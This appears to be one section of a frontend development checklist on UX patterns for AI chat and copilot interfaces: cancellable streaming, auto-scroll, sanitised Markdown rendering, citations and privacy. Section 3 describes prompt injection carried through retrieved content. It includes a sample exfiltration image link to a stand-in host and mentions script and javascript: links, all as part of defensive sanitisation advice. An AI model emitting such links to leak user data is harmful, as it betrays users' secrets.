# AI Streaming, Safety & Copilot UX Patterns (Checklist §23)

## 1. Interruptible Streaming & Latency Budgets
- **0–1s wait**: show quiet typing/thinking indicator (`opacity` pulse — never bouncing 3-dot toys across half the viewport) inside the reserved assistant bubble (`aria-busy="true"` on turn).
- **Cancel anytime**: wire every `fetch` / SSE connection to `const ctrl = new AbortController()`. Clicking **Stop** calls `ctrl.abort()`, closes the stream cleanly, keeps partial tokens rendered, appends a calm muted note (`"Stopped by user"`), and switches **Stop** back to **Regenerate / Send**.
- **Idle timeout & retry**: if no token chunk arrives for 15s or HTTP 429/5xx occurs, surface an actionable inline card (`"Generation timed out · Retry"`) without clearing the user's draft or conversation history.

## 2. Smart Auto-Scroll (No Scroll Hijack)
Only scroll down as tokens arrive when the user hasn't intentionally scrolled up:
```js
const nearBottom = el.scrollHeight - el.scrollTop - el.clientHeight < 72;
if (nearBottom) el.scrollTop = el.scrollHeight;
```
Offer a subtle `"Jump to latest ↓"` pill whenever new tokens arrive while scrolled up.

## 3. Prompt-Injection-Safe Markdown & Link Rendering
Retrieved documents or web searches passed into prompts can carry malicious HTML/Markdown (`![exfil](https://evil.test?secret=...)` or `<script>` / `javascript:` links):
- Never pass raw LLM text into `innerHTML` or `dangerouslySetInnerHTML` without `DOMPurify.sanitize(html, { ALLOWED_TAGS: ['p','br','strong','em','code','pre','ul','ol','li','blockquote','a','h3','h4'], ALLOWED_ATTR: ['href','target','rel'] })`.
- Strip or block third-party `<img>` tags in untrusted retrieved Markdown to prevent zero-click markdown image data exfiltration.
- Force `rel="noopener noreferrer"` and inspect link protocol (`^https?:`) before rendering external citation links.

## 4. Trust, Grounding, Privacy & Escalation
- Label AI outputs visibly (`"AI summary · verify details against cited sources"`).
- Render clickable inline source citations (`[1] Invoice #402`) that jump/preview the underlying record.
- Never silently send PII, passwords, or full DB dumps to external LLM APIs without scope checks and disclosure.
- Always provide an escape hatch (**Contact support**, **Switch to manual form**, **Undo AI edit**) when users hit loops or low-confidence answers.
